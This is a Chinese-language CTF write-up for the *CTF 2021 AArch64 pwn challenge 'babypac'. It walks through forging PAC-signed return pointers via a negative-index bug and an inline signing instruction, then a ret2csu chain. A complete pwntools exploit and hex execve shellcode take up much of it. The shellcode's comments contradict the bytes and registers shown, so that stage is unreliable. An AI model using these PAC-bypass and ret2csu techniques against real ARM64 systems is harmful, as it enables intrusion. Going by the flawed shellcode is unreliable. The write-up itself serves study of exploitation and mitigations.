# babypac Writeup

## 题目信息
- 比赛：*CTF 2021（starCTF / sixstars）
- 类别：pwn
- 名称：babypac
- 架构：AArch64（ARM64），运行于 `qemu-aarch64 -cpu max -L . ./chall`（qemu-user 模拟）
- 端口：`tcp 1337`（`socat` 转 qemu-user）
- 参考：官方仓库 `sixstars/starctf2021/pwn-babypac`（含 `main.c` 与 `solve.py`）

## 编译与保护
源码头部给出了编译命令（这是理解整道题的关键）：

```bash
clang -s --target=aarch64-linux-gnu -march=armv8.3a -mbranch-protection=pac-ret -z now -o chall main.c
```

- `-march=armv8.3a`：开启 ARMv8.3 的 **PAC（Pointer Authentication）** 指令。
- `-mbranch-protection=pac-ret`：每个函数序言插入 `paciasp`（用 `sp` 作 modifier 对返回地址 `x30` 签名），结尾用 `retaa`（`autiasp; ret`）校验后再返回。**直接覆盖返回地址会因为 PAC 校验失败而 SIGILL。**
- `-z now`：Full RELRO（GOT 只读，不能写 GOT 劫持）。
- `checksec`：No canary、NX enabled、No PIE（基址 `0x400000`）、Full RELRO。

## 程序结构（来自 main.c）
全局结构体 `W`（位于 `0x412030`）：

```c
struct block { size_t num; size_t locked; };   // 0x10 字节
struct w {
    char name[0x20];      // 0x412030 .. 0x412050
    struct block pool[5]; // 0x412050 .. 0x4120a0
} W;
```

菜单：`1.add 2.lock 3.show 4.auth 5.exit`。各功能：

- `add()`：在 `pool[]` 中找第一个空位，`read_num()`（`fgets`+`atoi`，**返回 int，再 `sxtw` 符号扩展成 64 位**）写入 `pool[i].num`，`locked=0`。
- `lock(idx)`：核心 gadget。检查 `if (idx >= 5) return;`，然后：
  ```c
  size_t x = W.pool[idx].num;
  __asm__ __volatile__("pacia %0, sp" : "=r"(x) : "0"(x));  // 隐藏的签名指令！
  x = encrypt_func(x);                                      // xorshift 混淆
  W.pool[idx].num = x; W.pool[idx].locked = 1;
  ```
- `show()`：`printf("name: %s\n", W.name);` 然后逐项 `printf("%d: %ld\n", i, W.pool[i].num);`（locked 的打印 `**censored**`）。
- `auth(idx)`：检查 `idx >= 5` 后，取常量 `tmp = 1145141919810`（`0x10a9fc70042`，梗数），`pacia tmp, sp`，若 `W.pool[idx].num == encrypt_func(tmp)` 则调用 `win()`。
- `win()`：漏洞点。
  ```c
  void win() { char buf[0x20]; read(0, buf, 0x100); }  // 栈溢出 0x20 -> 0x100
  ```
  序言 `paciasp`，结尾 `retaa`。

xorshift（可逆）：
```c
size_t encrypt_func(size_t x){
    x ^= x << 7; x ^= x >> 11; x ^= x << 31; x ^= x >> 13; return x;
}
```

## 关键地址（No PIE，固定）
| 符号 | 地址 |
|---|---|
| `W.name` | `0x412030` |
| `W.pool[0]` | `0x412050` |
| `win`（溢出函数） | `0x400bdc` |
| `lock` 中 `pacia x,sp` | `0x400b8c` |
| `auth` 中 `pacia x,sp` | `0x400d68` |
| `__libc_csu_init` 调用 gadget (`csu2`) | `0x400fd8` |
| `__libc_csu_init` 收尾 gadget (`csu1`) | `0x400ff8` |
| `got['read']` | `0x411fd8` |
| 第二阶段落地点 | `0x412060` |

## 漏洞一：负索引越界（`lock` / `auth`）
`idx` 是 `int`，校验只写 `if (idx >= 5) return;`，**负数直接绕过**。
由于 `pool` 紧跟在 `name` 后面：

```
&W.pool[ 0] = &W + 0x20
&W.pool[-1] = &W + 0x10   ->  name[0x10..0x18] = num,  name[0x18..0x20] = locked
&W.pool[-2] = &W + 0x00   ->  name[0x00..0x08] = num,  name[0x08..0x10] = locked
```

而 `name` 在 `babypac()` 开头由我们直接 `read(0, W.name, 0x20)` 写入。于是：
- `lock(-2)` 会用 `pacia x, sp` 给 `name[0:8]` 签名，混淆后写回 `name[0:8]`，并把 `name[8:0x10]=1`。
- `lock(-1)` 会给 `name[0x10:0x18]` 签名+混淆，写回，`name[0x18:0x20]=1`。
- `auth(-1)` 检查 `name[0x10:0x18]` 与 `name[0x18:0x20]`。

## 漏洞二：PAC 是“用 sp 做 modifier” + sp 在三处相等
本题的 PAC 全部以 **`sp`** 作 modifier：
- `lock` 的 `pacia x, sp`：在 `sub sp, sp, #0x30` 之后，`sp = S − 0x30`（`S` = `babypac` 循环里的 sp）。
- `auth` 的 `pacia x, sp`：同样 `sub sp, sp, #0x30`，`sp = S − 0x30`。
- `win` 的 `retaa`(`autiasp`)：入口 `sp = S − 0x30`（caller `auth` 的帧 sp），`sub sp,#0x30` → `S−0x60`，结尾 `add sp,#0x30` → `S−0x30`。

由于 `lock`、`auth`、`win` 都从 `babypac` 的同一循环里被调用、且帧大小都是 `0x30`，**三处 `pacia`/`autia` 用的 modifier 完全相同（`S − 0x30`）**。这意味着：
1. `lock(-1)` 用 `pacia(1145141919810, sp)` 产生的值，与 `auth(-1)` 内部 `pacia(1145141919810, sp)` 产生的值**逐位相等** → `auth` 校验通过 → 进入 `win()`。
2. `lock(-2)` 用 `pacia(我们选的地址, sp)` 产生的“已签名指针”，可以被 `win()` 的 `autiasp` 正确剥离 PAC → 我们能让 `win` 返回到任意我们选定的地址。

> IDA 反编译看不到 `pacia` 这条内联汇编指令，必须看汇编（`0x400b8c: pacia x8, sp`）才能发现这个“免费签名 gadget”。

## 解题流程

### Step 1：布置 `name`
用 `read` 把下面 32 字节塞进 `W.name`：
```
name[0x00:0x08] = 0x400FF8        (csu1，我们伪造的返回地址)
name[0x08:0x10] = 0
name[0x10:0x18] = 1145141919810  (auth 的魔数，供 lock(-1) 预签名)
name[0x18:0x20] = 0
```

### Step 2：`lock(-1)` 与 `lock(-2)` 触发签名
- `lock(-1)`：`pacia(1145141919810, sp)` → `encrypt_func(...)` 写回 `name[0x10:0x18]`，`name[0x18:0x20]=1`（满足 `auth` 的 `locked==1`）。
- `lock(-2)`：`pacia(0x400FF8, sp)` → `encrypt_func(...)` 写回 `name[0x00:0x08]`，`name[0x08:0x10]=1`。

### Step 3：`show()` 泄露已签名指针
`show()` 用 `%s` 打印 `W.name`，开头 8 字节就是 `encrypt_func(pacia(0x400FF8, sp))`。
逆 `encrypt_func`（xorshift 严格可逆，按下标逆序反解）即可还原 `a = pacia(0x400FF8, sp)` —— 一个对 `csu1` 合法签名的指针。

xorshift 逆函数：
```python
def unshiftl(a, s, m=2**64-1):
    i = 0
    while i*s < 64:
        lenm = ((2**64-1) >> (64-s)) << (s*i)
        a ^= ((a & lenm) << s) & m
        i += 1
    return a
def unshiftr(a, s, m=2**64-1):
    i = 0
    while i*s < 64:
        lenm = (((2**64-1) << (64-s)) & (2**64-1)) >> (s*i)
        a ^= ((a & lenm) >> s) & m
        i += 1
    return a
# 逆序对应： x^=x>>13; x^=x<<31; x^=x>>11; x^=x<<7
a = unshiftr(a, 13); a = unshiftl(a, 31)
a = unshiftr(a, 11); a = unshiftl(a, 7)
```

### Step 4：`auth(-1)` 通过，触发 `win()`
`auth(-1)` 比对 `name[0x10:0x18]`（由 `lock(-1)` 产生）与 `encrypt_func(pacia(1145141919810, sp))`。两者 modifier 相同 → 相等 → 调用 `win()`。

### Step 5：在 `win()` 里 PAC-aware 栈溢出 + ret2csu
`win()` 帧（`sub sp,#0x30`）：`buf` 在 `sp`，`x29/x30` 保存在 `[sp,#0x20]`。`read(0, buf, 0x100)` 一次写入 0x100 字节，覆盖到 `x29`(`+0x20`)、`x30`(`+0x28`) 及更深处。

把 `x30` 设成 Step 3 泄露的 `a`（`pacia(0x400FF8, sp)`）。`win` 的 `retaa` 用同一 `sp=S−0x30` 做 `autiasp`，校验通过，剥 PAC 后 `x30 = 0x400FF8`（`csu1`）→ `ret` 落到 ret2csu 收尾 gadget。

随后用经典 ret2csu：

```python
csu1 = 0x400FF8   # ldp x19,x20,[sp,#0x10]; ldp x21,x22,[sp,#0x20];
                   # ldp x23,x24,[sp,#0x30]; ldp x29,x30,[sp],#0x40; ret
csu2 = 0x400FD8   # ldr x3,[x21,x19,8]; mov x2,x24; mov x1,x23; mov w0,w22; blr x3; ...
got_read = 0x411FD8
stage2_addr = 0x412060

payload  = b"A"*0x28                       # buf(0x20) + saved x29(8)
payload += p64(a)                          # saved x30 = 已签名 csu1，过 autiasp
# —— 以下位于 win ret 之后，sp = S-0x30 ——
payload += p64(0)            + p64(csu2)   # (对齐) + 第一段 ret 目标=csu2
payload += p64(0)            + p64(1)      # x19=0, x20=1  (csu1 加载的)
payload += p64(got_read)     + p64(0)      # x21=got['read'], x22=0 -> w0=0
payload += p64(stage2_addr)  + p64(0x100)  # x23=0x412060(写入点), x24=0x100 -> x2=0x100
payload += p64(0)            + p64(csu2)   # x29, x30=csu2 (第一段 ret 后落到 csu2)
# —— 第一段 csu2 调用 read(0, 0x412060, 0x100) 读第二阶段 ——
# 之后 csu2 自增 x19=1，cmp x20(1) 等于 x19(1)，落到 csu1 再次加载下一组
payload += p64(0)            + p64(1)      # x19=0, x20=1
payload += p64(stage2_addr)  + p64(0)      # x21=0x412060, x22=0
payload += p64(0)            + p64(0)      # x23=0, x24=0
# csu2 第二段: x3 = [0x412060 + 0] = 0x412068 -> blr 跳到 0x412068 执行 shellcode
```

第一段 ret2csu 通过 `blr x3` 调用 `read(0, 0x412060, 0x100)`，把第二阶段（`p64(0x412068)+aarch64 shellcode`）读到 `0x412060`。
第二段 ret2csu 用 `x3 = [0x412060] = 0x412068`，`blr x3` 跳到 `0x412068` 执行刚写入的 shellcode。

### Step 6：执行 shellcode（qemu-user 不强制 NX）
注意：`checksec` 显示 `NX enabled`，但题目跑在 **qemu-user** 下。qemu-user 用 TCG 把“被跳到的任意 guest 字节”翻译成 host 代码后放进自己的可执行 code cache 执行，**并不依据 guest 页的 X 位去拦截**。因此 `.bss`(`0x412060`) 虽是 RW，仍可执行第二阶段 shellcode。

第二阶段是无内存依赖的 aarch64 `execve("/bin/sh", NULL, NULL)` 寄存器型 shellcode（用 `movz/movk` 在 `x1` 拼出 `"/bin/sh"`，`x0`/`x2` 置 0，`x8=0xdd`(SYS_execve)，`svc #0x133`）：

```python
sc  = p64(0x412068)                       # 写在 0x412060，作为第二段 csu2 的 [x21] 取址目标
sc += bytes.fromhex(
    "e1458cd2" "21cdadf2" "e165cef2" "010de0f2"  # 拼 "/bin/sh" 到 x1
    "e18f1ff8"                             # str x1,[sp,#-8]!  (字符串结尾)
    "e1031faa" "e2031faa"                  # x0=0, x2=0
    "e063218b"                             # mov x8, sp  -> x8 指向字符串
    "a81b80d2"                             # mov x8, #0xdd  (SYS_execve=221)
    "e16602d4"                             # svc #0x133
)
io.send(sc)
```

拿到 `/bin/sh` 后：`cat /flag.txt` → 得到 flag（提交前请确认真实值，本文不展示具体 flag 内容，统一记为 `***REDACTED***`）。

## 完整 exp（远程）

```python
from pwn import *
context.arch = 'aarch64'
context.log_level = 'info'

# io = process(['qemu-aarch64','-cpu','max','-L','.','./chall'])
io = remote('target', 1337)

csu1, csu2 = 0x400FF8, 0x400FD8
got_read    = 0x411FD8
stage2_addr = 0x412060
MAGIC       = 1145141919810      # auth 的 0x10a9fc70042

def lock(idx):
    io.sendlineafter(b'>> ', b'2'); io.sendlineafter(b'idx: ', str(idx).encode())
def show():
    io.sendlineafter(b'>> ', b'3')
def auth(idx):
    io.sendlineafter(b'>> ', b'4'); io.sendlineafter(b'idx: ', str(idx).encode())

def unshiftl(a, s, m=2**64-1):
    i = 0
    while i*s < 64:
        lenm = ((2**64-1) >> (64-s)) << (s*i)
        a ^= ((a & lenm) << s) & m; i += 1
    return a
def unshiftr(a, s, m=2**64-1):
    i = 0
    while i*s < 64:
        lenm = (((2**64-1) << (64-s)) & (2**64-1)) >> (s*i)
        a ^= ((a & lenm) >> s) & m; i += 1
    return a

# 1) 布置 name
name  = p64(csu1) + p64(0) + p64(MAGIC) + p64(0)
io.sendafter(b'name: ', name)

# 2) 负索引签名 + 泄露
lock(-1)
lock(-2)
show()
io.recvuntil(b'name: ')
a = u64(io.recv(8, timeout=2))
a = unshiftr(a, 13); a = unshiftl(a, 31)
a = unshiftr(a, 11); a = unshiftl(a, 7)
log.success('forged signed ptr -> 0x%x' % a)

# 3) 过 auth，进 win
auth(-1)

# 4) PAC-aware 栈溢出 + ret2csu
payload  = b'A'*0x28 + p64(a)
payload += p64(0)           + p64(csu2)
payload += p64(0)           + p64(1)
payload += p64(got_read)    + p64(0)
payload += p64(stage2_addr) + p64(0x100)
payload += p64(0)           + p64(csu2)
payload += p64(0)           + p64(1)
payload += p64(stage2_addr) + p64(0)
payload += p64(0)           + p64(0)
io.send(payload)

# 5) 第二阶段 shellcode (execve("/bin/sh",0,0))
sc  = p64(0x412068)
sc += bytes.fromhex('e1458cd2' '21cdadf2' 'e165cef2' '010de0f2'
                    'e18f1ff8' 'e1031faa' 'e2031faa'
                    'e063218b' 'a81b80d2' 'e16602d4')
io.send(sc)

io.interactive()        # cat /flag.txt  ->  ***REDACTED***
```

## 关键点回顾
1. **负索引越界**让 `lock`/`auth` 作用到 `name` 上，且 `name` 由开头的 `read` 完全可控。
2. `lock` 里有 **`pacia x, sp` 内联 gadget**（反编译看不见，必须读汇编），用它把任意值用与 `win` 返回校验**相同的 modifier** 签名。
3. `lock` / `auth` / `win` 三者 `pacia`/`autia` 的 `sp` 都是 `S−0x30`，因此：`auth` 校验天然通过；`win` 的 `retaa` 接受我们伪造的已签名 `csu1` 指针。
4. `show()` 的 `%s` 泄露签名后的 `name[0:8]`，xorshift 可逆还原出 PAC 指针。
5. `win()` 内 `read(0, buf, 0x100)` 是栈溢出；`x30` 用泄露的签名指针过 PAC，再 ret2csu。
6. ret2csu 调 `read(0, 0x412060, 0x100)` 写入 aarch64 shellcode，第二段 csu2 `blr` 跳过去执行。
7. qemu-user 不强制 guest NX，shellcode 在 `.bss` 即可执行 → `execve("/bin/sh")` → 读 `flag`（`***REDACTED***`）。